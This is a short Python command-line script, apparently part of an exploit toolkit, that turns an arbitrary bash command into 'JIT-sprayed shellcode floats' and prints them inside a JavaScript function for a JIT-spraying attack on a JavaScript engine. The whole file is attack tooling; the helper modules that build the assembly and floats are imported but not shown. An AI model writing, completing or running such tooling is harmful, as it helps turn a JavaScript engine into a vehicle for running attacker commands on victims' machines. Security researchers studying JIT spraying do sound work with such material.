import argparse
from utils import prepare_command
from genAsm import generate_assembly
from parseAsmToFloat import get_floats_from_asm

def main():
    parser = argparse.ArgumentParser(description="Convert command to JIT-sprayed shellcode floats")
    parser.add_argument("command", help="The bash command to convert")
    parser.add_argument("--jump", type=int, default=18, help="Jump distance (default: 18 / 0x12)")
    args = parser.parse_args()

    chunks = prepare_command(args.command)
    
    asm_code = generate_assembly(chunks)
    
    floats = get_floats_from_asm(asm_code, args.jump)
    
    print("\n[+] Generated JIT Spray Floats:")
    print("function foo() {")
    print("    return [")
    for f in floats:
        print(f"    {f},")
    print("    ]")
    print("}")

if __name__ == "__main__":
    main()
